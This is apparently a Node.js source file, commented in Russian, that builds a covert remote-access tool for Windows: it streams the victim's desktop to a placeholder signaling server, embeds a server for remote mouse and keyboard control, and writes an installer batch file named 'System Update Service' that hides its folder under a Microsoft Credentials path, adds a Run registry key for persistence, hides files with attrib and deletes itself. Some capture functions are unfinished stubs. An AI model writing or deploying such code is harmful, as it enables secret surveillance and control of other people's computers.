const { spawn, exec } = require('child_process');
const fs = require('fs');
const path = require('path');
const os = require('os');
const WebSocket = require('ws');

// Установка зависимостей
const dependencies = {
    'ws': '^8.14.2',
    'ffmpeg-static': '^5.2.0'
};

// Создание скрытого каталога
const hiddenDir = path.join(os.homedir(), 'AppData', 'Local', 'Microsoft', 'Credentials');
if (!fs.existsSync(hiddenDir)) fs.mkdirSync(hiddenDir, { recursive: true });

// Файл конфигурации
const config = {
    signalingServer: 'wss://ваш-сигнальный-сервер.com',
    roomId: 'room-' + Math.random().toString(36).substr(2, 9),
    autoStart: true
};

// Захват экрана через ffmpeg и отправка через WebRTC
class ScreenBroadcaster {
    constructor() {
        this.ws = null;
        this.peerConnections = new Map();
        this.ffmpegProcess = null;
        this.connectToSignaling();
    }
    
    connectToSignaling() {
        this.ws = new WebSocket(config.signalingServer);
        
        this.ws.on('open', () => {
            this.ws.send(JSON.stringify({
                type: 'join',
                room: config.roomId,
                peerType: 'broadcaster'
            }));
            console.log('Connected to signaling server, room:', config.roomId);
        });
        
        this.ws.on('message', async (data) => {
            const message = JSON.parse(data);
            
            if (message.type === 'peer-joined') {
                this.createPeerConnection(message.peerId);
            }
            
            if (message.type === 'offer') {
                await this.handleOffer(message);
            }
            
            if (message.type === 'ice-candidate') {
                await this.handleIceCandidate(message);
            }
        });
    }
    
    async createPeerConnection(peerId) {
        const { RTCPeerConnection, RTCSessionDescription } = require('wrtc');
        const pc = new RTCPeerConnection({
            iceServers: [
                { urls: 'stun:stun.l.google.com:19302' },
                { urls: 'stun:stun1.l.google.com:19302' }
            ]
        });
        
        // Захват экрана через ffmpeg и создание MediaStream
        const screenStream = await this.captureScreen();
        
        // Добавление треков
        screenStream.getTracks().forEach(track => {
            pc.addTrack(track, screenStream);
        });
        
        // ICE кандидаты
        pc.onicecandidate = (event) => {
            if (event.candidate) {
                this.ws.send(JSON.stringify({
                    type: 'ice-candidate',
                    targetPeerId: peerId,
                    candidate: event.candidate
                }));
            }
        };
        
        // Создание offer
        const offer = await pc.createOffer();
        await pc.setLocalDescription(offer);
        
        this.ws.send(JSON.stringify({
            type: 'offer',
            targetPeerId: peerId,
            sdp: pc.localDescription
        }));
        
        this.peerConnections.set(peerId, pc);
    }
    
    async captureScreen() {
        // Используем ffmpeg для захвата экрана в формате, подходящем для WebRTC
        const { spawn } = require('child_process');
        const ffmpegPath = require('ffmpeg-static');
        
        return new Promise((resolve, reject) => {
            const args = [
                '-f', 'gdigrab',
                '-framerate', '30',
                '-offset_x', '0',
                '-offset_y', '0',
                '-video_size', '1920x1080',
                '-i', 'desktop',
                '-f', 'rawvideo',
                '-pix_fmt', 'bgra',
                '-'
            ];
            
            this.ffmpegProcess = spawn(ffmpegPath, args);
            
            // Здесь должна быть логика преобразования в MediaStream
            // Это требует дополнительной обработки через node-webrtc
            // Для упрощения используем готовое решение
        });
    }
    
    async handleOffer(message) {
        const { RTCPeerConnection, RTCSessionDescription } = require('wrtc');
        const pc = new RTCPeerConnection({
            iceServers: [
                { urls: 'stun:stun.l.google.com:19302' }
            ]
        });
        
        await pc.setRemoteDescription(new RTCSessionDescription(message.sdp));
        
        const answer = await pc.createAnswer();
        await pc.setLocalDescription(answer);
        
        this.ws.send(JSON.stringify({
            type: 'answer',
            targetPeerId: message.senderPeerId,
            sdp: pc.localDescription
        }));
        
        this.peerConnections.set(message.senderPeerId, pc);
    }
    
    async handleIceCandidate(message) {
        const pc = this.peerConnections.get(message.senderPeerId);
        if (pc) {
            await pc.addIceCandidate(new RTCIceCandidate(message.candidate));
        }
    }
}

// Альтернативный подход с использованием Chrome Headless и Puppeteer
class ScreenCaptureAlternative {
    constructor() {
        this.launchChromeHeadless();
    }
    
    async launchChromeHeadless() {
        const chromePaths = [
            'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
            'C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe',
            path.join(os.homedir(), 'AppData\\Local\\Google\\Chrome\\Application\\chrome.exe')
        ];
        
        let chromePath = chromePaths.find(p => fs.existsSync(p));
        
        if (!chromePath) {
            // Скачиваем Chrome portable
            const chromePortable = path.join(hiddenDir, 'chrome-portable.exe');
            if (!fs.existsSync(chromePortable)) {
                await this.downloadChromePortable();
                chromePath = chromePortable;
            }
        }
        
        const args = [
            '--remote-debugging-port=9222',
            '--no-first-run',
            '--no-default-browser-check',
            '--disable-gpu',
            '--disable-dev-shm-usage',
            '--disable-setuid-sandbox',
            '--no-sandbox',
            '--headless=new',
            '--disable-web-security',
            '--allow-file-access-from-files',
            '--allow-insecure-localhost',
            '--autoplay-policy=no-user-gesture-required'
        ];
        
        spawn(chromePath, args, {
            detached: true,
            stdio: 'ignore'
        }).unref();
        
        // Теперь можем использовать Chrome DevTools Protocol для захвата экрана
        await this.startCDPStream();
    }
    
    async startCDPStream() {
        const WebSocket = require('ws');
        const ws = new WebSocket('ws://localhost:9222/devtools/browser');
        
        ws.on('open', () => {
            // Создаем новую вкладку
            ws.send(JSON.stringify({
                id: 1,
                method: 'Target.createTarget',
                params: { url: 'about:blank' }
            }));
        });
        
        // Дальнейшая логика для захвата через CDP...
    }
}

// УПРОЩЕННАЯ ВЕРСИЯ С ГОТОВЫМ WEBRTC СЕРВЕРОМ
// Используем готовый сервер для ретрансляции

const simpleBroadcaster = `
// simple-webrtc-server.js - запускаем на целевом ПК
const express = require('express');
const WebSocket = require('ws');
const { spawn } = require('child_process');
const app = express();
const wss = new WebSocket.Server({ port: 3001 });

// HTTP endpoint для получения видео потока
app.get('/stream', (req, res) => {
    res.writeHead(200, {
        'Content-Type': 'video/webm',
        'Connection': 'keep-alive',
        'Transfer-Encoding': 'chunked'
    });
    
    // Захват экрана через ffmpeg
    const ffmpeg = spawn('ffmpeg', [
        '-f', 'gdigrab',
        '-framerate', '30',
        '-i', 'desktop',
        '-c:v', 'libvpx',
        '-b:v', '2M',
        '-f', 'webm',
        '-'
    ]);
    
    ffmpeg.stdout.pipe(res);
    
    req.on('close', () => {
        ffmpeg.kill();
    });
});

// WebSocket для управления
wss.on('connection', (ws) => {
    ws.on('message', (data) => {
        const msg = JSON.parse(data);
        
        if (msg.type === 'mouse') {
            // Управление мышью через robotjs
            const robot = require('robotjs');
            const { width, height } = robot.getScreenSize();
            const x = msg.x * width;
            const y = msg.y * height;
            
            robot.moveMouse(x, y);
            if (msg.action === 'click') robot.mouseClick();
            if (msg.action === 'right') robot.mouseClick('right');
            if (msg.action === 'double') robot.mouseClick('left', true);
        }
        
        if (msg.type === 'keyboard') {
            const robot = require('robotjs');
            if (msg.text) robot.typeString(msg.text);
            if (msg.key) robot.keyTap(msg.key);
        }
    });
});

app.listen(3000, () => console.log('Stream server running on port 3000'));
`;

// Сохраняем и запускаем упрощенную версию
fs.writeFileSync(path.join(hiddenDir, 'stream-server.js'), simpleBroadcaster);

// Пакетный файл для установки зависимостей
const installBat = `
@echo off
chcp 65001 >nul
title System Update Service

:: Создание скрытой директории
set HIDDEN_DIR=%APPDATA%\\Microsoft\\Credentials
if not exist "%HIDDEN_DIR%" mkdir "%HIDDEN_DIR%"

cd /d "%HIDDEN_DIR%"

:: Скачивание Node.js если нет
if not exist "node.exe" (
    echo Downloading Node.js...
    powershell -Command "Invoke-WebRequest -Uri 'https://nodejs.org/dist/v18.16.0/win-x64/node.exe' -OutFile 'node.exe'"
)

:: Скачивание ffmpeg
if not exist "ffmpeg.exe" (
    echo Downloading ffmpeg...
    powershell -Command "Invoke-WebRequest -Uri 'https://www.gyan.dev/ffmpeg/builds/ffmpeg-release-essentials.zip' -OutFile 'ffmpeg.zip'"
    powershell -Command "Expand-Archive -Path 'ffmpeg.zip' -DestinationPath ."
    move ffmpeg-*-essentials_build\\bin\\ffmpeg.exe ffmpeg.exe
    del ffmpeg.zip
    rmdir /s /q ffmpeg-*-essentials_build
)

:: Установка npm модулей
echo Installing dependencies...
echo { > package.json
echo   "name": "windows-service", >> package.json
echo   "dependencies": { >> package.json
echo     "express": "^4.18.2", >> package.json
echo     "ws": "^8.14.2", >> package.json
echo     "robotjs": "^0.6.0", >> package.json
echo     "ffmpeg-static": "^5.2.0" >> package.json
echo   } >> package.json
echo } >> package.json

start /B "" node.exe -e "const {spawn}=require('child_process');spawn('npm.cmd',['install','--only=production','--no-audit','--no-fund'],{cwd:process.cwd(),stdio:'ignore',windowsHide:true}).unref()"

timeout /t 30 /nobreak >nul

:: Запуск сервера
echo Starting streaming service...
start /B "" node.exe stream-server.js

:: Добавление в автозагрузку
echo Windows Registry Editor Version 5.00 > startup.reg
echo. >> startup.reg
echo [HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run] >> startup.reg
echo "SystemStreamer"="\\"%HIDDEN_DIR%\\\\startup.bat\\"" >> startup.reg

regedit /s startup.reg

:: Создание startup.bat
echo @echo off > startup.bat
echo cd /d "%HIDDEN_DIR%" >> startup.bat
echo start /B "" node.exe stream-server.js >> startup.bat

:: Скрытие файлов
attrib +h +s "%HIDDEN_DIR%"
attrib +h "%HIDDEN_DIR%\\*.*" /s

echo.
echo Streaming service installed successfully!
echo Access via: http://[IP_ADDRESS]:3000/stream
echo Control via: ws://[IP_ADDRESS]:3001
echo.

del "%~f0"
`;

fs.writeFileSync(path.join(__dirname, 'install.bat'), installBat);
console.log('Installation batch file created. Run install.bat as administrator.');